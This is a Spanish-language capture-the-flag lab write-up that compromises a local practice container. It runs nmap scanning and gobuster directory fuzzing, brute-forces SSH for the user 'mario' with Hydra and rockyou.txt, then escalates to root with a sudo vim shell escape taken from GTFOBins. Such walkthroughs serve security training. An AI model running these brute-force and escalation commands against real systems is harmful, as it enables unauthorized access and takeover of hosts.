***
## Writeup

Levantar la maquina 

```bash
 bash auto_deploy.sh trust.tar 
```

Hacemos ping para ver si la maquina esta conectada o no

```bash
ping -c 1 172.18.0.2  
```

Reconocimiento 

```bash
nmap -p- -sS --min-rate 5000 --open -Pn -v -n $ip -oG ports.tmp
```

modificar el nmapA

```bash
nmap -p- -sS -sC -sV --min-rate 5000 --open -Pn -vvv -n $ip -oG ports.tmp
```

![[Pasted image 20241121185135.png]]

Puertos **abiertos** Puerto **80 -> HTTP** Puerto **22 -> SSH**

## Fuzzing

Hacemos fuzzing al puerto 80 para ver si cuelga algun directorio o archivo de la raiz.
se puede hacer con sudo o solo sin privilegios
```bash
gobuster dir -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt -u "http://172.18.0.2" -x .php, .html, .py, .txt, .env, .js
```

generar reporte 

```bash
gobuster dir -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt -u "http://172.18.0.2" -x .php, .html, .py, .txt, .env, .js > reporteDirectorio
```

![[Pasted image 20241121193711.png]]

Si buscamos el archivo encontrado, sale esto en el navegador 
![[Pasted image 20241121201815.png]]


ya tenemos el nombre del usuario mario.
Utilizamos **hydra** para hacer un ataque de diccionario por SSH.

```bash
hydra -l mario -P /usr/share/wordlists/rockyou.txt ssh://172.18.0.2 -t 4
```

![[Pasted image 20241121202516.png]]

nos conectamos con ssh  mario@172.18.0.2
![[Pasted image 20241121202656.png]]
dentro de servidor revisamos que shell tenemos
con echo $SHELL
ver que previlegios tenemos 
con sudo -l
para escalar privilegios usamos : **https://gtfobins.github.io/gtfobins/vim/**
```
sudo vim -c ':!/bin/sh'
```

![[Pasted image 20241121205528.png]]

![[Pasted image 20241121205617.png]]


